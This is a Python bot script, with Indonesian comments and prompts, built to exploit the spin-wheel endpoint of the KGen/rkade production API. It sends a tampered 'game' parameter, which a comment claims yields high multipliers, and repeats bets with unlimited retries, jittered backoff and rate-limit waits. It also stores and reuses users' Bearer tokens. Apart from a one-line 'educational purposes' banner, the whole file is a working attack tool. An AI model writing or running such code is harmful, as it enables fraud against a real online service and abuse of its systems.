import requests
import json
import time
import os
import sys
from datetime import datetime
import random

class KGenAutoExploit:
    def __init__(self):
        self.BASE_URL = "https://prod-api-backend.kgen.io"
        self.SPIN_ENDPOINT = "/rkade/kgen/v2/spin/wheel"
        self.TOKEN_FILE = "kgen_tokens.json"
        
        # Config tetap
        self.EXPLOIT_GAME_VALUE = "wh"  # Empty string untuk multiplier tinggi
        self.BET_AMOUNT = 1000          # ← sesuai permintaan
        self.CURRENCY = "k_point"
        self.SPIN_COUNT = 30
        self.DELAY_SECONDS = 3
        # self.MAX_RETRIES = 5  # ← sekarang tidak dipakai lagi karena infinite
        
        # Load tokens
        self.tokens = self._load_tokens()
        self.current_token = None
        
        # Statistics
        self.stats = {
            "total_spins": 0,
            "successful_spins": 0,
            "failed_spins": 0,
            "retry_count": 0,
            "total_bet": 0,
            "total_payout": 0,
            "start_time": None,
            "end_time": None
        }
        
        self.headers = {
            "Content-Type": "application/json",
            "Origin": "https://rkade.kgen.io",
            "Referer": "https://rkade.kgen.io/",
            "source": "website",
            "request-source": "website",
            "sec-gpc": "1",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
        }
    
    def _load_tokens(self):
        if os.path.exists(self.TOKEN_FILE):
            try:
                with open(self.TOKEN_FILE, 'r') as f:
                    return json.load(f)
            except:
                return {}
        return {}
    
    def _save_tokens(self):
        try:
            with open(self.TOKEN_FILE, 'w') as f:
                json.dump(self.tokens, f, indent=2)
        except:
            pass
    
    def _add_token(self, token, alias=None):
        if not token.startswith("eyJ"):
            print("❌ Format token tidak valid!")
            return False
        
        try:
            import jwt
            decoded = jwt.decode(token, options={"verify_signature": False})
            user_id = decoded.get("sub") or decoded.get("username", "unknown")
            exp_time = decoded.get("exp", 0)
            
            if alias is None:
                alias = f"user_{user_id[:8]}"
            
            self.tokens[alias] = {
                "token": token,
                "user_id": user_id,
                "added": datetime.now().isoformat(),
                "expires": exp_time
            }
            
            self._save_tokens()
            print(f"✅ Token '{alias}' berhasil disimpan!")
            return True
            
        except Exception as e:
            print(f"❌ Gagal decode token: {e}")
            return False
    
    def _select_token(self):
        if not self.tokens:
            print("❌ Tidak ada token yang tersimpan!")
            return False
        
        print("\n🔐 TOKEN YANG TERSIMPAN:")
        print("-" * 50)
        
        tokens_list = list(self.tokens.items())
        for i, (alias, data) in enumerate(tokens_list, 1):
            expires = data.get("expires", 0)
            if expires:
                exp_time = datetime.fromtimestamp(expires)
                now = datetime.now()
                if exp_time < now:
                    status = "🔴 EXPIRED"
                else:
                    hours_left = (exp_time - now).total_seconds() / 3600
                    status = f"🟢 {hours_left:.1f} jam"
            else:
                status = "⚠️  UNKNOWN"
            
            print(f"{i}. {alias}")
            print(f"   User: {data.get('user_id', 'unknown')}")
            print(f"   Status: {status}")
            print(f"   Added: {data.get('added', 'unknown')[:19]}")
        
        print("\n0. Tambah token baru")
        print("-" * 50)
        
        try:
            choice = int(input("\nPilih token (nomor): "))
            if choice == 0:
                return self._add_new_token()
            elif 1 <= choice <= len(tokens_list):
                selected_alias, selected_data = tokens_list[choice - 1]
                self.current_token = selected_data["token"]
                self.headers["Authorization"] = f"Bearer {self.current_token}"
                print(f"✅ Token '{selected_alias}' dipilih!")
                return True
            else:
                print("❌ Pilihan tidak valid!")
                return False
        except:
            print("❌ Input tidak valid!")
            return False
    
    def _add_new_token(self):
        print("\n➕ TAMBAH TOKEN BARU")
        print("-" * 50)
        
        token = input("Masukkan Bearer token: ").strip()
        if not token.startswith("eyJ"):
            print("❌ Format token tidak valid!")
            return False
        
        alias = input("Beri nama/alias untuk token ini (optional): ").strip()
        
        if self._add_token(token, alias or None):
            self.current_token = token
            self.headers["Authorization"] = f"Bearer {self.current_token}"
            return True
        return False
    
    def _test_token(self):
        if not self.current_token:
            return False
        
        print("🔐 Testing token validity...")
        
        payload = {
            "game": "wheel",
            "bet": {
                "amount": self.BET_AMOUNT,
                "currency": self.CURRENCY
            }
        }
        
        try:
            response = requests.post(
                self.BASE_URL + self.SPIN_ENDPOINT,
                headers=self.headers,
                json=payload,
                timeout=10
            )
            
            if response.status_code == 200:
                print("✅ Token VALID")
                return True
            elif response.status_code == 400:
                error_data = response.json()
                if error_data.get("error", {}).get("code") == "INSUFFICIENT_BALANCE":
                    print("✅ Token valid, tapi balance tidak cukup")
                    return True
                else:
                    print(f"❌ API Error: {error_data}")
                    return False
            elif response.status_code == 401:
                print("❌ Token EXPIRED")
                return False
            else:
                print(f"⚠️  Status: {response.status_code}")
                return False
                
        except Exception as e:
            print(f"❌ Connection error: {e}")
            return False
    
    def run_auto_exploit(self):
        if not self.current_token:
            print("❌ Tidak ada token yang dipilih!")
            return
        
        if not self._test_token():
            print("❌ Token tidak valid, coba token lain!")
            return
        
        print("\n" + "="*70)
        print("🚀 K-GEN AUTO SPAM EXPLOIT BOT")
        print("="*70)
        print(f"🎯 Target Spins   : {self.SPIN_COUNT}")
        print(f"💰 Bet per spin  : {self.BET_AMOUNT:,} {self.CURRENCY}")
        print(f"🎮 Game value    : '{self.EXPLOIT_GAME_VALUE}'")
        print(f"⏱️  Delay sukses : {self.DELAY_SECONDS} detik")
        print("🔄 Mode          : SPAM RETRY INFINITE sampai berhasil")
        print("="*70 + "\n")
        
        total_bet = self.SPIN_COUNT * self.BET_AMOUNT
        print(f"⚠️  TOTAL BET ESTIMASI: {total_bet:,} {self.CURRENCY}")
        confirm = input("Mulai SPAM auto-exploit? (y/n): ").lower()
        if confirm != 'y':
            print("❌ Dibatalkan!")
            return
        
        print("\n" + "="*70)
        print("🤖 BOT STARTED - MODE SPAM AKTIF")
        print("    (akan terus mencoba sampai berhasil atau token mati)")
        print("="*70)
        
        self.stats["start_time"] = datetime.now()
        
        for spin_num in range(1, self.SPIN_COUNT + 1):
            attempt = 0
            spin_start = time.time()
            
            while True:
                attempt += 1
                
                if attempt > 1:
                    base_delay = min(30, 0.8 + (attempt ** 1.4) * 0.7)
                    jitter = random.uniform(-0.6, 1.2)
                    sleep_time = base_delay + jitter
                    print(f"\n   🔄 ATTEMPT {attempt} | Spin {spin_num}/{self.SPIN_COUNT} | tunggu ~{sleep_time:.1f}s")
                    time.sleep(max(0.3, sleep_time))
                
                result = self._execute_single_spin(spin_num, attempt-1)
                status = result.get("status", "unknown")
                
                if status == "success":
                    self._process_success_result(result, spin_num)
                    self.stats["retry_count"] += (attempt - 1)
                    break
                
                if status in ["unauthorized", "token_expired", "forbidden"]:
                    print("\n❌ TOKEN INVALID / EXPIRED / DIBLOKIR → bot dihentikan")
                    self.stats["end_time"] = datetime.now()
                    self._show_final_stats()
                    return
                
                elif status == "rate_limited":
                    print("   🚦 Kena RATE LIMIT (429) → sleep 60 detik...")
                    time.sleep(60)
                    continue
                
                elif status in ["timeout", "gateway_timeout", "connection_error", "server_error"]:
                    print(f"   ⚠️  {status.upper()} → mencoba lagi...")
                    continue
                
                else:
                    error_msg = result.get("error", "tidak diketahui")
                    print(f"   ❗ {status} | {error_msg} → tetap retry...")
                    continue
            
            if spin_num < self.SPIN_COUNT:
                for remaining in range(self.DELAY_SECONDS, 0, -1):
                    sys.stdout.write(f"\r   ⏳ Delay antar spin: {remaining} detik... ")
                    sys.stdout.flush()
                    time.sleep(1)
                print("\n" + "-"*60)
        
        self.stats["end_time"] = datetime.now()
        self._show_final_stats()
    
    def _execute_single_spin(self, spin_num, retry_num=0):
        payload = {
            "game": self.EXPLOIT_GAME_VALUE,
            "bet": {
                "amount": self.BET_AMOUNT,
                "currency": self.CURRENCY
            }
        }
        
        try:
            start_time = time.time()
            response = requests.post(
                self.BASE_URL + self.SPIN_ENDPOINT,
                headers=self.headers,
                json=payload,
                timeout=20
            )
            response_time = time.time() - start_time
            
            return self._process_response(response, response_time)
            
        except requests.exceptions.Timeout:
            return {"status": "timeout", "error": "Request timeout"}
        except requests.exceptions.ConnectionError:
            return {"status": "connection_error", "error": "Connection failed"}
        except Exception as e:
            return {"status": "error", "error": str(e)}
    
    def _process_response(self, response, response_time):
        result = {
            "status_code": response.status_code,
            "response_time": response_time,
            "timestamp": datetime.now().strftime("%H:%M:%S")
        }
        
        if response.status_code == 200:
            try:
                data = response.json()
                if data.get("success"):
                    visual_result = data["data"]["visualResult"]
                    segment = visual_result["segment"]
                    
                    result.update({
                        "status": "success",
                        "spin_id": data["data"]["spinId"],
                        "segment_idx": segment["segmentIdx"],
                        "multiplier": segment["multiplier"],
                        "reward_currency": segment["rewardCurrency"],
                        "payout": self.BET_AMOUNT * segment["multiplier"],
                        "raw_response": data
                    })
                else:
                    result.update({
                        "status": "api_error",
                        "error": data.get("error", {}),
                        "raw_response": data
                    })
                    
            except json.JSONDecodeError:
                result.update({
                    "status": "parse_error",
                    "raw_response": response.text[:200]
                })
                
        elif response.status_code == 400:
            try:
                error_data = response.json()
                result.update({
                    "status": "bad_request",
                    "error": error_data.get("error", {}),
                    "raw_response": error_data
                })
            except:
                result.update({
                    "status": "bad_request",
                    "raw_response": response.text[:200]
                })
                
        elif response.status_code == 401:
            result.update({
                "status": "unauthorized",
                "error": "Token expired or invalid"
            })
            
        elif response.status_code == 429:
            result.update({
                "status": "rate_limited",
                "error": "Too many requests"
            })
            
        elif response.status_code == 504:
            result.update({
                "status": "gateway_timeout",
                "error": "Server timeout"
            })
            
        elif response.status_code == 502 or response.status_code == 503:
            result.update({
                "status": "server_error",
                "error": f"Server error {response.status_code}"
            })
            
        else:
            result.update({
                "status": f"http_{response.status_code}",
                "raw_response": response.text[:200]
            })
            
        return result
    
    def _process_success_result(self, result, spin_num):
        self.stats["total_spins"] += 1
        self.stats["successful_spins"] += 1
        self.stats["total_bet"] += self.BET_AMOUNT
        self.stats["total_payout"] += result["payout"]
        
        if result["payout"] >= self.BET_AMOUNT:
            win_loss = "🟢 WIN"
        else:
            win_loss = "🔴 LOSS"
        
        profit_loss = result["payout"] - self.BET_AMOUNT
        
        print(f"\n🌀 SPIN {spin_num}/{self.SPIN_COUNT}")
        print(f"   ✅ SUCCESS | {win_loss} | Profit: {profit_loss:+.2f}")
        print(f"   ⚡ Response: {result['response_time']:.2f}s")
        print(f"   🎯 Segment: {result['segment_idx']}")
        print(f"   📈 Multiplier: {result['multiplier']}")
        print(f"   💰 Payout: {result['payout']:.2f} {result['reward_currency']}")
        print(f"   📊 Return: {(result['payout']/self.BET_AMOUNT*100):.2f}%")
        
        current_profit = self.stats["total_payout"] - self.stats["total_bet"]
        success_rate = (self.stats["successful_spins"] / self.stats["total_spins"] * 100) if self.stats["total_spins"] > 0 else 0
        
        print(f"\n   📈 RUNNING TOTALS:")
        print(f"      Spins: {self.stats['total_spins']} ({success_rate:.1f}% success)")
        print(f"      Retries total: {self.stats['retry_count']}")
        print(f"      Total Bet: {self.stats['total_bet']:,}")
        print(f"      Total Payout: {self.stats['total_payout']:.2f}")
        print(f"      Net Profit: {current_profit:+.2f}")
    
    def _show_final_stats(self):
        print("\n" + "="*70)
        print("📊 FINAL STATISTICS")
        print("="*70)
        
        total_profit = self.stats["total_payout"] - self.stats["total_bet"]
        success_rate = (self.stats["successful_spins"] / self.SPIN_COUNT * 100) if self.SPIN_COUNT > 0 else 0
        
        if self.stats["start_time"] and self.stats["end_time"]:
            duration = self.stats["end_time"] - self.stats["start_time"]
            duration_str = str(duration).split('.')[0]
        else:
            duration_str = "N/A"
        
        print(f"\n⏱️  DURASI: {duration_str}")
        print(f"🎯 TARGET SPINS: {self.SPIN_COUNT}")
        print(f"✅ SUCCESSFUL SPINS: {self.stats['successful_spins']} ({success_rate:.1f}%)")
        print(f"❌ FAILED SPINS: {self.stats['failed_spins']}")
        print(f"🔄 TOTAL RETRIES: {self.stats['retry_count']}")
        print(f"💰 TOTAL BET: {self.stats['total_bet']:,} {self.CURRENCY}")
        print(f"🏆 TOTAL PAYOUT: {self.stats['total_payout']:.2f} {self.CURRENCY}")
        print(f"📈 NET PROFIT/LOSS: {total_profit:+.2f} {self.CURRENCY}")
        
        print(f"\n📊 AVERAGE PER SPIN:")
        if self.stats["successful_spins"] > 0:
            avg_payout = self.stats["total_payout"] / self.stats["successful_spins"]
            avg_return = (avg_payout / self.BET_AMOUNT * 100)
            print(f"   Avg Payout: {avg_payout:.2f}")
            print(f"   Avg Return: {avg_return:.2f}%")
        else:
            print(f"   N/A (no successful spins)")
        
        print("\n" + "="*70)
        
        if total_profit > 0:
            print("✅ PROFIT MADE!")
        elif total_profit < 0:
            print("⚠️  LOSS INCURRED")
        else:
            print("📊 BREAK EVEN")
        
        self._save_session_results()
    
    def _save_session_results(self):
        session_data = {
            "timestamp": datetime.now().isoformat(),
            "stats": self.stats,
            "config": {
                "bet_amount": self.BET_AMOUNT,
                "spin_count": self.SPIN_COUNT,
                "game_value": self.EXPLOIT_GAME_VALUE,
                "delay": self.DELAY_SECONDS
            }
        }
        
        try:
            results_file = "kgen_results.json"
            all_results = []
            
            if os.path.exists(results_file):
                with open(results_file, 'r') as f:
                    all_results = json.load(f)
            
            all_results.append(session_data)
            
            with open(results_file, 'w') as f:
                json.dump(all_results, f, indent=2)
            
            print(f"📝 Results saved to {results_file}")
        except:
            print("⚠️  Could not save results to file")

def main():
    print("🎰 K-GEN AUTO SPAM EXPLOIT BOT")
    print("⚠️  FOR EDUCATIONAL PURPOSES ONLY\n")
    
    bot = KGenAutoExploit()
    
    while True:
        print("\n" + "="*70)
        print("📋 MAIN MENU")
        print("="*70)
        print("1. Select Token & Run Auto-Exploit")
        print("2. Add New Token")
        print("3. View Saved Tokens")
        print("4. Exit")
        print("="*70)
        
        choice = input("\nPilihan (1-4): ").strip()
        
        if choice == "1":
            if bot._select_token():
                bot.run_auto_exploit()
        
        elif choice == "2":
            bot._add_new_token()
        
        elif choice == "3":
            if bot.tokens:
                print("\n🔐 SAVED TOKENS:")
                for alias, data in bot.tokens.items():
                    print(f"\n{alias}:")
                    print(f"  User: {data.get('user_id')}")
                    print(f"  Added: {data.get('added')}")
            else:
                print("❌ Tidak ada token yang tersimpan!")
        
        elif choice == "4":
            print("👋 Exiting...")
            break
        
        else:
            print("❌ Pilihan tidak valid!")
        
        input("\nPress Enter to continue...")

if __name__ == "__main__":
    main()